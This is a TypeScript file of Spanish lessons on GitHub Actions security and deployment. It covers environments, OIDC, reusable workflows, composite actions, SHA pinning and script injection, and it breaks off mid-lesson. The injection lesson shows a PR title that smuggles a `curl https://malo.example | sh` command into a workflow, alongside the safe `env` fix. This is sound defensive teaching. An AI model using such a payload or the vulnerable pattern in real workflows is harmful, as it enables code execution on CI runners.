import type { Lesson } from "../../types";

/** GitHub Actions, formato guiado. Lecciones 17–24. Plan: docs/curriculum/github-actions.md */
const lessons: Lesson[] = [
  {
    slug: "github-actions-entornos-y-aprobaciones",
    title: "Entornos y aprobaciones: de staging a producción",
    summary: "Despliega a staging y a producción con environments: secretos propios, revisores obligatorios, ramas permitidas y un plan de rollback.",
    skillId: "github-actions",
    level: "intermedio",
    minutes: 8,
    module: "Secretos, permisos y despliegues",
    objective: "desplegar a staging y a producción con environments, revisores y ramas permitidas, y planificar un rollback.",
    blocks: [
      {
        type: "p",
        text: "Tu workflow ya despliega solo. Ahora el equipo pide garantías: que a producción llegue solo lo que está en `main`, que alguien revise antes de cada despliegue y que primero se pruebe en staging, una copia del sistema donde equivocarse no cuesta clientes.",
      },
      {
        type: "term",
        term: "Environment (entorno)",
        definition: "un destino de despliegue configurado en el repositorio, como `staging` o `produccion`, con sus propios secretos, variables y reglas de protección.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en la bóveda de un banco. Para entrar no basta con trabajar ahí: tienes que estar en la lista, ir en horario permitido y que un supervisor te acompañe. Recién adentro accedes a lo que guarda. Un environment funciona igual: el job pasa las reglas y solo entonces recibe sus secretos.",
      },
      { type: "h2", text: "Las reglas de protección" },
      {
        type: "list",
        items: [
          "**Revisores obligatorios:** el job espera hasta que una persona o equipo de la lista lo apruebe.",
          "**Ramas y etiquetas permitidas:** por ejemplo, solo `main` puede desplegar en `produccion`.",
          "**Temporizador:** espera unos minutos antes de empezar, por si alguien quiere frenarlo.",
          "**Secretos del entorno:** llegan al job solo después de pasar las reglas.",
        ],
      },
      {
        type: "callout",
        tone: "info",
        text: "Las reglas se configuran en **Settings → Environments**. En repositorios privados, algunas protecciones dependen del plan de GitHub que tengas; revisa la documentación de tu plan.",
      },
      {
        type: "code",
        lang: "yaml",
        code: `jobs:
  staging:
    needs: build
    runs-on: ubuntu-latest
    environment: { name: staging, url: "https://staging.mitienda.com" }
    steps:
      - uses: actions/download-artifact@v4
        with: { name: web, path: dist/ }
      - run: ./scripts/desplegar.sh staging
  produccion:
    needs: staging                         # solo si staging salió bien
    runs-on: ubuntu-latest
    environment: { name: produccion, url: "https://mitienda.com" }
    steps:
      - uses: actions/download-artifact@v4
        with: { name: web, path: dist/ }
      - run: ./scripts/desplegar.sh produccion && ./scripts/smoke-test.sh`,
        caption: "El mismo build pasa por staging y, si alguien aprueba, llega a producción.",
      },
      {
        type: "diagram",
        caption: "Un pipeline de despliegue: un build, dos entornos y una aprobación en el medio.",
        layout: "flow",
        nodes: [
          { label: "build", sub: "sube el artefacto" },
          { label: "staging", sub: "despliega y prueba" },
          { label: "Aprobación", sub: "revisor obligatorio", highlight: true },
          { label: "produccion", sub: "mismo artefacto" },
          { label: "Smoke test", sub: "¿la web responde?" },
        ],
      },
      {
        type: "check",
        question: "El job `produccion` declara `environment: produccion`, que exige un revisor. El build terminó hace una hora y nadie aprobó. ¿Qué pasa?",
        options: [
          "El job despliega igual después de un tiempo de espera, porque la revisión es solo un aviso para el equipo.",
          "El job queda en pausa, sin los secretos de producción, hasta que alguien de la lista lo apruebe o lo rechace.",
          "El job falla de inmediato, porque nadie aprobó dentro de los primeros minutos del run.",
        ],
        answer: 1,
        explanation: "Las reglas se evalúan antes de que el job empiece. Mientras no haya aprobación, el job espera y los secretos del entorno no llegan al runner.",
      },
      { type: "h2", text: "Cuando algo sale mal: el rollback" },
      {
        type: "term",
        term: "Smoke test",
        definition: "una prueba rápida después de desplegar que revisa lo básico, como que la página principal responda, para detectar un desastre a tiempo.",
      },
      {
        type: "term",
        term: "Rollback",
        definition: "volver a la versión anterior que funcionaba cuando un despliegue sale mal.",
      },
      {
        type: "p",
        text: "Un buen plan de rollback es un workflow con `workflow_dispatch` que recibe la versión a restaurar y la despliega. Pruébalo cada tanto: el día que lo necesites no es momento de descubrir que no funciona. Llenar `environment.url` también ayuda: la pestaña Deployments muestra qué commit está en cada entorno.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Error típico: volver a construir en el job de producción. Si construyes de nuevo, despliegas algo que nadie probó en staging. Construye una vez, sube el artefacto y despliega ese mismo artefacto en cada entorno.",
      },
      {
        type: "try",
        prompt: "Tu equipo quiere: solo `main` despliega a producción, siempre con aprobación de alguien del equipo de plataforma, y nunca dos despliegues a la vez. ¿Qué configuras y dónde?",
        answer: "En Settings → Environments, el entorno `produccion` con la rama permitida `main` y el equipo de plataforma como revisor obligatorio. En el workflow, el job con `environment: produccion` y un `concurrency` con grupo fijo `deploy-produccion` y `cancel-in-progress: false`.",
      },
      {
        type: "check",
        question: "Alguien crea una rama `prueba-rapida` y modifica el workflow para desplegar desde ahí a `produccion`. El entorno solo permite la rama `main`. ¿Qué pasa?",
        options: [
          "Despliega, porque el workflow de esa rama lo pide y las reglas del entorno son solo una sugerencia.",
          "El job es rechazado: la regla del entorno no permite esa rama, y los secretos de producción nunca llegan.",
          "Despliega, pero sin secretos: el job corre igual con valores vacíos y termina en verde sin hacer nada útil.",
        ],
        answer: 1,
        explanation: "Las reglas del entorno viven en la configuración del repositorio, no en el workflow. Cambiar el YAML no alcanza para saltárselas.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Para desplegar en la nube, ese job todavía necesita credenciales. En la próxima lección vas a ver cómo obtenerlas sin guardar ninguna clave, con OIDC.",
      },
    ],
    keyTakeaways: [
      "Un environment tiene secretos propios y reglas: revisores, ramas permitidas y temporizador.",
      "Los secretos del entorno llegan al job solo después de pasar sus reglas.",
      "Construye una vez y despliega el mismo artefacto en staging y en producción.",
      "Ten un rollback como workflow manual y pruébalo antes de necesitarlo.",
    ],
  },
  {
    slug: "github-actions-oidc-despliegues-sin-secretos",
    title: "OIDC: desplegar en la nube sin claves guardadas",
    summary: "Despliega en AWS con credenciales temporales gracias a OIDC: id-token, el claim sub y una condición de confianza estricta.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 8,
    module: "Secretos, permisos y despliegues",
    objective: "desplegar en AWS con credenciales temporales y escribir una condición de confianza estricta.",
    blocks: [
      {
        type: "p",
        text: "La forma clásica de desplegar en la nube desde un CI era crear una clave de acceso y guardarla como secreto. Esa clave no vence: si se filtra en un log o en un artefacto, quien la encuentre puede usarla durante meses, desde cualquier lugar.",
      },
      {
        type: "term",
        term: "OIDC (OpenID Connect)",
        definition: "un estándar para que un servicio demuestre quién es con un token firmado. Aquí, GitHub firma un token que dice «soy el job X del repositorio Y» y la nube lo verifica.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como entrar a un edificio de oficinas con tu documento. No llevas una llave permanente: muestras quién eres, recepción te da una tarjeta que vale por el día y se anota tu visita. Si la pierdes, mañana ya no abre nada.",
      },
      { type: "h2", text: "Cómo funciona" },
      {
        type: "diagram",
        caption: "Con OIDC no se guarda ninguna clave: el job pide un token, la nube lo verifica y entrega credenciales que vencen pronto.",
        layout: "flow",
        nodes: [
          { label: "Job pide token", sub: "permiso id-token: write" },
          { label: "GitHub lo firma", sub: "repo, rama, entorno" },
          { label: "AWS verifica", sub: "¿coincide la condición?", highlight: true },
          { label: "Credenciales", sub: "temporales" },
          { label: "Despliegue", sub: "y quedan auditadas" },
        ],
      },
      {
        type: "term",
        term: "Claim",
        definition: "un dato dentro del token, como el repositorio, la rama o el entorno. El más importante es `sub`, que resume desde dónde viene el job.",
      },
      {
        type: "p",
        text: "En AWS configuras una vez a GitHub como proveedor de identidad y creas un **rol**: un conjunto de permisos que alguien puede «ponerse» por un rato, si cumple una condición. El `sub` tiene formatos como `repo:acme/tienda:ref:refs/heads/main` para un push a `main`, o `repo:acme/tienda:environment:produccion` si el job usa un environment.",
      },
      {
        type: "code",
        lang: "json",
        code: `"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:acme/tienda:environment:produccion"
  }
}`,
        caption: "Parte de la política de confianza del rol en AWS: solo el entorno produccion de acme/tienda puede usarlo.",
      },
      {
        type: "check",
        question: "La condición del rol solo revisa `aud` (la audiencia) y no `sub`. ¿Qué riesgo hay?",
        options: [
          "Ninguno: `aud` ya identifica a tu repositorio, porque GitHub la arma con su nombre.",
          "Que cualquier repositorio de GitHub, incluso de otra persona, pueda pedir credenciales con ese rol.",
          "Que las credenciales duren más de una hora y sigan sirviendo después del job.",
        ],
        answer: 1,
        explanation: "`aud` es igual para todos los que usan GitHub con AWS. Lo que identifica a tu repositorio y entorno es `sub`; sin esa condición, el rol queda abierto.",
      },
      { type: "h2", text: "El workflow" },
      {
        type: "code",
        lang: "yaml",
        code: `jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: produccion
    permissions:
      id-token: write          # pedir el token OIDC
      contents: read
    steps:
      - uses: actions/download-artifact@v4
        with: { name: web, path: dist/ }
      - uses: aws-actions/configure-aws-credentials@v5
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-tienda-produccion
          aws-region: sa-east-1
      - run: aws s3 sync dist/ s3://tienda-produccion --delete`,
        caption: "No hay ningún secreto: el ARN (el identificador del rol en AWS) no es sensible, porque solo sirve con un token válido.",
      },
      {
        type: "list",
        items: [
          "`id-token: write` permite pedir el token; no da permisos de escritura en el repositorio.",
          "`role-to-assume` es el rol que creaste en AWS.",
          "La acción cambia el token por credenciales temporales y las deja listas para la CLI de AWS.",
          "Cada sesión queda registrada en AWS: sabes qué workflow hizo cada cambio.",
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Si el job declara un `environment`, el `sub` pasa a incluir el entorno y deja de incluir la rama. Es el error más común: la condición espera `ref:refs/heads/main` y llega `environment:produccion`. El mensaje típico es «Not authorized to perform sts:AssumeRoleWithWebIdentity».",
      },
      {
        type: "try",
        prompt: "Quieres dos roles: uno de solo lectura para revisar cambios de infraestructura en los PRs, y otro con escritura para aplicar en producción. ¿Qué `sub` pondrías en cada condición?",
        answer: "El de lectura: `repo:acme/tienda:pull_request`, que es el `sub` de los jobs disparados por PRs. El de escritura: `repo:acme/tienda:environment:produccion`, así solo un job que pasó las reglas del entorno puede usarlo. Nunca uses comodines amplios como `repo:acme/*` en roles con escritura.",
      },
      {
        type: "check",
        question: "Tu job de despliegue falla con «Not authorized to perform sts:AssumeRoleWithWebIdentity». Acabas de agregarle `environment: produccion`. ¿Qué revisas primero?",
        options: [
          "Que el secreto con las claves de AWS guardado en el repositorio no haya vencido ni se haya rotado.",
          "Que la condición `sub` del rol espere el formato con entorno: `repo:…:environment:produccion`.",
          "Que el runner tenga instalada la CLI de AWS en la versión que pide la acción.",
        ],
        answer: 1,
        explanation: "Con OIDC no hay secretos que venzan. Al agregar un environment cambió el `sub` del token, y la condición del rol ya no coincide.",
      },
      {
        type: "p",
        text: "La idea es la misma en Azure (credenciales federadas) y en Google Cloud (Workload Identity Federation), cada una con su acción de login. También la usan registros como npm y PyPI para publicar paquetes sin tokens guardados.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tu pipeline ya prueba, construye y despliega de forma segura. Si tienes diez repositorios, ¿copias todo esto diez veces? En el próximo módulo vas a reutilizarlo sin copiar y pegar.",
      },
    ],
    keyTakeaways: [
      "OIDC reemplaza claves guardadas por credenciales temporales emitidas a cada job.",
      "El job necesita `permissions: id-token: write` para pedir el token.",
      "La condición del rol debe revisar `sub`: repositorio y, mejor aún, entorno protegido.",
      "Al usar `environment`, el `sub` incluye el entorno y ya no la rama.",
    ],
    practice: ["github-actions-despliegue-oidc"],
  },
  {
    slug: "github-actions-workflows-reutilizables",
    title: "Workflows reutilizables: un pipeline para muchos repositorios",
    summary: "Llama a un pipeline compartido con workflow_call: inputs tipados, secretos explícitos, outputs y versiones con etiquetas.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 8,
    module: "Reutilizar sin copiar y pegar",
    objective: "llamar a un pipeline compartido con `workflow_call`, pasándole inputs y secretos y leyendo sus outputs.",
    blocks: [
      {
        type: "p",
        text: "Tu empresa tiene doce servicios en Node, cada uno con su CI copiado del anterior. Un día descubres que falta `timeout-minutes` en todos. Arreglarlo son doce PRs, y seguro alguno se queda sin cambiar. Lo ideal sería mantener el pipeline en un solo lugar.",
      },
      {
        type: "term",
        term: "Workflow reutilizable",
        definition: "un workflow que otros workflows pueden llamar como si fuera un job, pasándole parámetros. Se marca con el evento `workflow_call`.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como una función en programación. La escribes una vez con sus parámetros y la llamas desde muchos lugares. Si la mejoras, todos los que la llaman reciben la mejora. Igual que con una función, cambiar sus parámetros puede romper a quienes la usan.",
      },
      { type: "h2", text: "El workflow que se reutiliza" },
      {
        type: "code",
        lang: "yaml",
        code: `# acme/plataforma/.github/workflows/node-ci.yml
on:
  workflow_call:
    inputs:
      node-version: { type: string, default: "24" }
    secrets:
      NPM_TOKEN: { required: false }
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: "\${{ inputs.node-version }}", cache: npm }
      - run: npm ci && npm test`,
        caption: "El equipo de plataforma mantiene este archivo en un repositorio central.",
      },
      {
        type: "p",
        text: "`workflow_call` declara qué recibe: `inputs` con tipo (`string`, `number`, `boolean`) y los `secrets` que necesita. Adentro se leen con `inputs.node-version` y `secrets.NPM_TOKEN`. También puede declarar `outputs` para devolver datos al que lo llama.",
      },
      { type: "h2", text: "Llamarlo desde cada servicio" },
      {
        type: "code",
        lang: "yaml",
        code: `# En cada repositorio de servicio: .github/workflows/ci.yml
on: [pull_request]
permissions:
  contents: read
jobs:
  ci:
    uses: acme/plataforma/.github/workflows/node-ci.yml@v2   # uses a nivel de job
    with:
      node-version: "22"
    secrets:
      NPM_TOKEN: \${{ secrets.NPM_TOKEN }}   # pasa solo lo necesario`,
      },
      {
        type: "list",
        items: [
          "El `uses` va **a nivel de job**, no dentro de `steps`, y ese job no lleva `runs-on`.",
          "Después de la `@` va la versión del workflow: una etiqueta, una rama o un SHA.",
          "`secrets: inherit` pasa todos los secretos; pasarlos uno por uno documenta y limita qué recibe.",
          "Los permisos del token solo pueden reducirse en el workflow llamado, nunca ampliarse.",
        ],
      },
      {
        type: "check",
        question: "Alguien escribe el `uses` del workflow reutilizable dentro de `steps`, como si fuera una acción. ¿Qué pasa?",
        options: [
          "Funciona igual que a nivel de job, porque GitHub detecta que es un workflow.",
          "Falla: un workflow reutilizable reemplaza a un job entero y se llama con `uses` en el job.",
          "Se ejecuta, pero sin los inputs, porque `with` solo funciona a nivel de job.",
        ],
        answer: 1,
        explanation: "Un workflow reutilizable trae sus propios jobs y runners. Por eso se llama donde iría un job. Lo que va dentro de `steps` son acciones.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Si el repositorio central es privado, debe permitir el acceso desde los demás repositorios de la organización en **Settings → Actions → Access**. Sin eso, los servicios no pueden llamarlo y el error no siempre es claro.",
      },
      { type: "h2", text: "Versionar lo compartido" },
      {
        type: "p",
        text: "Trata el workflow compartido como una librería. Publica versiones con etiquetas (`v2`, `v2.1.0`), escribe qué cambió y deja los cambios incompatibles para una versión mayor. Así cada servicio actualiza cuando puede y no se rompe por sorpresa.",
      },
      {
        type: "compare",
        caption: "Qué referencia usar al llamar un workflow compartido",
        columns: ["Ventaja", "Riesgo"],
        rows: [
          { label: "@main", values: ["Siempre lo último", "Un cambio roto llega a todos a la vez"] },
          { label: "@v2", values: ["Recibe arreglos compatibles", "Depende de que el central esté bien protegido"] },
          { label: "@SHA", values: ["Exactamente lo revisado", "Hay que actualizar a mano o con Dependabot"] },
        ],
      },
      {
        type: "try",
        prompt: "Tu workflow central necesita devolver el porcentaje de cobertura para que el servicio lo muestre. ¿Qué agregarías en cada lado?",
        answer: "En el central: en `workflow_call`, una sección `outputs` con `cobertura` cuyo `value` apunte a `jobs.test.outputs.cobertura`, y que el job `test` publique ese output desde un step. En el servicio: otro job con `needs: ci` que lea `needs.ci.outputs.cobertura`.",
      },
      {
        type: "check",
        question: "El workflow central declara `permissions: contents: write`, pero el que lo llama tiene `permissions: contents: read`. ¿Qué permiso recibe el token en el central?",
        options: ["`contents: write`, porque lo declara el workflow central y es el que se ejecuta.", "`contents: read`: el llamado puede reducir permisos, pero no ampliarlos.", "Ninguno, porque los dos bloques se contradicen y se anulan."],
        answer: 1,
        explanation: "El que llama pone el techo. Así un workflow compartido no puede darse más poder del que el repositorio le concede.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Un workflow reutilizable comparte jobs enteros. A veces solo quieres reutilizar tres pasos dentro de jobs distintos. Para eso están las acciones compuestas, el tema de la próxima lección.",
      },
    ],
    keyTakeaways: [
      "Un workflow con `on: workflow_call` se reutiliza como si fuera un job.",
      "Se llama con `uses` a nivel de job, con `with` para inputs y `secrets` explícitos.",
      "El que llama pone el techo de permisos: el llamado solo puede reducirlos.",
      "Versiona lo compartido con etiquetas y cambios incompatibles solo en versiones mayores.",
    ],
  },
  {
    slug: "github-actions-acciones-compuestas",
    title: "Acciones compuestas: pasos que se repiten",
    summary: "Empaqueta pasos repetidos en una acción compuesta con action.yml, inputs y outputs, y decide cuándo conviene frente a un workflow reutilizable.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 7,
    module: "Reutilizar sin copiar y pegar",
    objective: "empaquetar pasos repetidos en una acción compuesta y decidir cuándo usarla frente a un workflow reutilizable.",
    blocks: [
      {
        type: "p",
        text: "En tu repositorio hay cinco workflows distintos: tests, E2E, build, publicación y reportes. Todos empiezan con los mismos tres pasos: instalar Node, restaurar la caché e instalar dependencias. Los jobs son distintos, así que un workflow reutilizable no encaja. Lo que se repite son pasos.",
      },
      {
        type: "term",
        term: "Acción compuesta",
        definition: "una acción hecha de varios steps, definida en un archivo `action.yml`, que se usa como un solo paso dentro de cualquier job.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Si un workflow reutilizable es un menú completo del día, una acción compuesta es una salsa preparada. No reemplaza al plato: la agregas en el paso que quieras de tu propia receta, y todos los platos que la usan quedan con el mismo sabor.",
      },
      { type: "h2", text: "Escribir una" },
      {
        type: "code",
        lang: "yaml",
        code: `# .github/actions/preparar-node/action.yml
name: Preparar Node
description: Instala Node con caché e instala dependencias
inputs:
  node-version: { description: Versión de Node, default: "24" }
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v7
      with: { node-version: "\${{ inputs.node-version }}", cache: npm }
    - run: npm ci --no-audit --no-fund
      shell: bash               # obligatorio en cada run de una acción compuesta`,
        caption: "La acción vive en una carpeta del repositorio, con su action.yml.",
      },
      {
        type: "code",
        lang: "yaml",
        code: `steps:
  - uses: actions/checkout@v7
  - uses: ./.github/actions/preparar-node   # acción local del mismo repo
    with: { node-version: "22" }
  - run: npm run e2e`,
      },
      {
        type: "list",
        items: [
          "`runs.using: composite` dice que es una acción compuesta.",
          "Cada `run` dentro de ella debe declarar `shell`.",
          "Se usa como un step: comparte el runner, el disco y el código del job.",
          "Si es local, el job tiene que hacer checkout antes, porque la acción vive en el repositorio.",
        ],
      },
      {
        type: "check",
        question: "Usas `uses: ./.github/actions/preparar-node` como primer paso de un job, antes del checkout. Falla diciendo que no encuentra el `action.yml`. ¿Por qué?",
        options: [
          "Porque las acciones locales no existen y `uses` solo acepta acciones publicadas.",
          "Porque el runner arranca vacío: sin checkout, la carpeta de la acción no está en la máquina.",
          "Porque falta `shell: bash` en el paso, y sin eso el runner no lee el `action.yml`.",
        ],
        answer: 1,
        explanation: "Una acción local es un archivo del repositorio. Hasta que no hagas checkout, el runner no tiene ese archivo.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Una acción compuesta no puede leer `secrets` directamente. Si necesita un token, recíbelo como input. Y adentro, pásalo a los comandos por `env`, igual que cualquier dato que no controlas.",
      },
      { type: "h2", text: "¿Cuál elegir?" },
      {
        type: "compare",
        caption: "Tres formas de reutilizar",
        columns: ["Reutiliza", "Úsala cuando…"],
        rows: [
          { label: "Workflow reutilizable", values: ["Jobs enteros, con runner y entorno", "quieres el mismo pipeline en muchos repos"] },
          { label: "Acción compuesta", values: ["Unos pocos steps", "repites pasos dentro de jobs distintos"] },
          { label: "Acción JavaScript o Docker", values: ["Lógica compleja, con tests", "la acción tiene lógica real y su propio ciclo de versiones"] },
        ],
      },
      {
        type: "p",
        text: "Una acción compuesta puede vivir en tu repositorio, como en el ejemplo, o en uno propio para compartirla entre proyectos. En ese caso se llama como cualquier otra acción, `acme/preparar-node@v1`, y se versiona con etiquetas igual que un workflow reutilizable.",
      },
      {
        type: "try",
        prompt: "Tres equipos repiten estos pasos: autenticarse en el registro de Docker, construir la imagen y publicarla, cada uno dentro de sus propios jobs. ¿Workflow reutilizable o acción compuesta? ¿Por qué?",
        answer: "Acción compuesta: lo que se repite son pasos dentro de jobs que, por lo demás, son distintos en cada equipo. Si los tres tuvieran el mismo pipeline completo (tests, build, despliegue), convendría un workflow reutilizable.",
      },
      {
        type: "check",
        question: "Quieres que todos los repositorios de la organización usen el mismo pipeline de release, con su entorno protegido y sus permisos. ¿Qué eliges?",
        options: ["Una acción compuesta.", "Un workflow reutilizable.", "Copiar el archivo en cada repositorio."],
        answer: 1,
        explanation: "Un pipeline con varios jobs, entornos y permisos propios es exactamente lo que encapsula un workflow reutilizable. Una acción compuesta solo agrupa steps dentro de un job.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya reutilizas tus propias piezas. Pero también usas acciones escritas por otras personas, y cada una corre con acceso a tu código. En el último módulo vas a ver cómo elegirlas y protegerte.",
      },
    ],
    keyTakeaways: [
      "Una acción compuesta agrupa steps en un `action.yml` con `runs.using: composite`.",
      "Se usa como un step y comparte el runner y el disco del job.",
      "Cada `run` adentro necesita `shell`, y los secretos llegan como inputs.",
      "Workflow reutilizable para jobs enteros; acción compuesta para pasos repetidos.",
    ],
  },
  {
    slug: "github-actions-cadena-de-suministro",
    title: "Acciones de terceros y cadena de suministro",
    summary: "Evalúa una acción de terceros antes de usarla, fíjala por SHA y mantenla al día con Dependabot para no ejecutar código ajeno sin revisión.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 7,
    module: "En producción",
    objective: "evaluar una acción de terceros, fijarla por SHA y mantenerla al día con Dependabot.",
    blocks: [
      {
        type: "p",
        text: "En marzo de 2025 alguien comprometió una acción muy popular, `tj-actions/changed-files`, y movió sus etiquetas de versión a código malicioso que imprimía secretos en los logs. Miles de repositorios que usaban `@v45` ejecutaron ese código sin cambiar una línea.",
      },
      {
        type: "term",
        term: "Cadena de suministro",
        definition: "todo el código ajeno del que depende tu proyecto: librerías, imágenes y, en un CI, las acciones que usas. Si una pieza se compromete, te afecta a ti.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como un restaurante que compra ingredientes. Si el proveedor de harina tiene un problema, todos los panes salen mal, aunque la cocina haga todo bien. Por eso se elige bien al proveedor y se revisa lo que llega.",
      },
      { type: "h2", text: "Antes de agregar una acción" },
      {
        type: "list",
        ordered: true,
        items: [
          "**¿Quién la publica?** Prefiere las oficiales (`actions/*`) y las de proveedores verificados, como `aws-actions` o `docker`.",
          "**¿Está mantenida?** Mira su último release, sus issues abiertos y si usa un runtime de Node vigente.",
          "**¿La necesitas?** Si son diez líneas de shell, escríbelas tú en un `run`.",
          "**¿Qué recibe?** Dale solo los inputs, permisos y secretos que necesita.",
        ],
      },
      {
        type: "check",
        question: "Necesitas comentar en un PR. Encuentras una acción de terceros con pocas estrellas que lo hace. También tienes la CLI `gh`, que viene instalada en el runner. ¿Qué es más razonable?",
        options: [
          "La acción de terceros, porque es más cómoda y te ahorra escribir y mantener comandos propios.",
          "`gh pr comment` en un `run`, con el `GITHUB_TOKEN`: una dependencia menos que auditar.",
          "Las dos, por si una falla, así el comentario llega aunque una deje de funcionar.",
        ],
        answer: 1,
        explanation: "Cada `uses:` es código ajeno con acceso a tu job. Si una herramienta que ya está en el runner lo resuelve en una línea, no sumes dependencias.",
      },
      { type: "h2", text: "Fijar por SHA" },
      {
        type: "term",
        term: "SHA",
        definition: "el identificador único de un commit, de 40 caracteres. A diferencia de una etiqueta, no se puede mover a otro código.",
      },
      {
        type: "code",
        lang: "yaml",
        code: `steps:
  # SHA completo y, en un comentario, la versión que representa
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  # Para terceros, copia el SHA de la página del release y verifícalo
  - uses: un-proveedor/una-accion@<sha-de-40-caracteres> # v3.1.0`,
        caption: "La etiqueta va como comentario para que las personas sepan qué versión es.",
      },
      {
        type: "p",
        text: "Una etiqueta como `@v4` es cómoda, y para acciones oficiales es razonable. Pero el autor, o quien robe su cuenta, puede moverla. El SHA siempre apunta al mismo código. Para acciones de terceros, la práctica recomendada es fijar el SHA completo. Las organizaciones pueden incluso exigirlo en la configuración de Actions.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Un SHA corto (los primeros 7 caracteres) no alcanza: puede coincidir con otro commit. Usa siempre los 40 caracteres.",
      },
      { type: "h2", text: "Fijado no es congelado" },
      {
        type: "code",
        lang: "yaml",
        code: `# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule: { interval: weekly }
    groups:
      acciones: { patterns: ["*"] }   # un solo PR con todas las actualizaciones`,
        caption: "Dependabot abre PRs para actualizar acciones, también las fijadas por SHA.",
      },
      {
        type: "p",
        text: "Dependabot entiende los SHA con comentario de versión: cuando sale una versión nueva, abre un PR que cambia el SHA y el comentario. Tú revisas el cambio y decides. Así tienes lo mejor de los dos mundos: código fijo y actualizaciones con revisión.",
      },
      {
        type: "try",
        prompt: "Revisas un workflow con estas tres líneas: `actions/checkout@v7`, `alguien/deploy@main` y `otro/lint@v2`. Ordénalas de mayor a menor riesgo y di qué harías con cada una.",
        answer: "Mayor riesgo: `alguien/deploy@main`, una rama que cambia sin aviso; fíjala por SHA o reemplázala. Después, `otro/lint@v2`, una etiqueta movible de un tercero; fíjala por SHA. Menor riesgo: `actions/checkout@v7`, oficial; la etiqueta es aceptable, aunque también podrías fijar el SHA.",
      },
      {
        type: "check",
        question: "Fijaste todas tus acciones por SHA hace un año y nunca más las tocaste. ¿Qué problema puede aparecer?",
        options: [
          "Ninguno: con SHA ya estás seguro para siempre, porque el código fijado no puede cambiar.",
          "Te pierdes arreglos de seguridad y algunas pueden dejar de funcionar; por eso se combina con Dependabot.",
          "GitHub borra los SHA de más de un año y los workflows empiezan a fallar al descargar.",
        ],
        answer: 1,
        explanation: "Fijar protege de cambios no revisados, pero no trae mejoras. Las acciones con runtimes de Node viejos, por ejemplo, terminan sin soporte. Dependabot te propone las actualizaciones.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Las acciones ajenas no son la única puerta de entrada. A veces el peligro está en tu propio YAML: un título de PR que se convierte en un comando. Es el tema de la próxima lección.",
      },
    ],
    keyTakeaways: [
      "Cada acción que usas es código ajeno con acceso a tu job: elígela con criterio.",
      "Prefiere acciones oficiales o verificadas, y no agregues una si un `run` lo resuelve.",
      "Fija las acciones de terceros por SHA completo, con la versión en un comentario.",
      "Usa Dependabot para recibir actualizaciones revisables de esas acciones.",
    ],
  },
  {
    slug: "github-actions-inyeccion-y-pull-request-target",
    title: "Inyección de scripts y pull_request_target",
    summary: "Detecta y corrige dos fallas graves de los workflows: la inyección de scripts con datos del PR y el «pwn request» con pull_request_target.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "detectar y corregir una inyección de scripts y un «pwn request» en un workflow.",
    blocks: [
      {
        type: "p",
        text: "Un workflow saluda a quien abre un PR mostrando el título: `echo \"Gracias por: ${{ github.event.pull_request.title }}\"`. Parece inofensivo. Pero alguien abre un PR con un título que incluye comillas y un comando, y ese comando se ejecuta en tu runner.",
      },
      {
        type: "term",
        term: "Inyección de scripts",
        definition: "cuando un texto que controla otra persona, como el título de un PR, termina ejecutándose como parte de un comando en tu workflow.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como un formulario en papel donde alguien, en el campo «Nombre», escribe: «Juan. Además, entréguenle la caja fuerte». Si el empleado lee el formulario en voz alta y obedece todo lo que dice, el problema no es el formulario: es tratar un dato como una orden.",
      },
      { type: "h2", text: "Por qué pasa" },
      {
        type: "p",
        text: "Las expresiones `${{ }}` se reemplazan **como texto** dentro del script antes de ejecutarlo. Si el título es `a\"; curl https://malo.example | sh; echo \"`, el script final tiene tres comandos, y el del medio descarga y ejecuta lo que el atacante quiera.",
      },
      {
        type: "code",
        lang: "yaml",
        code: `# ❌ Vulnerable: el título se pega dentro del script
- run: echo "Gracias por: \${{ github.event.pull_request.title }}"

# ✅ Seguro: el título llega como variable de entorno; el shell no lo ejecuta
- env:
    TITULO: \${{ github.event.pull_request.title }}
  run: echo "Gracias por: $TITULO"`,
        caption: "La regla: los datos que no controlas pasan por env, nunca escritos dentro de run.",
      },
      {
        type: "list",
        items: [
          "Títulos y cuerpos de PRs e issues, y el texto de los comentarios.",
          "Nombres de ramas: `github.head_ref` puede contener comillas o `$(...)`.",
          "Mensajes de commit y nombres de autor.",
          "Cualquier input que acabe en un comando, también dentro de `actions/github-script`.",
        ],
      },
      {
        type: "check",
        question: "¿Cuál de estos steps es vulnerable a inyección?",
        options: [
          "`run: npm test`",
          "`run: git checkout ${{ github.head_ref }}`",
          "`env: RAMA: ${{ github.head_ref }}` y `run: git checkout \"$RAMA\"`",
        ],
        answer: 1,
        explanation: "El nombre de la rama lo elige quien abre el PR, y en la segunda opción se pega dentro del script. Pasarlo por `env` y usarlo entre comillas lo trata como dato.",
      },
      { type: "h2", text: "El «pwn request»" },
      {
        type: "term",
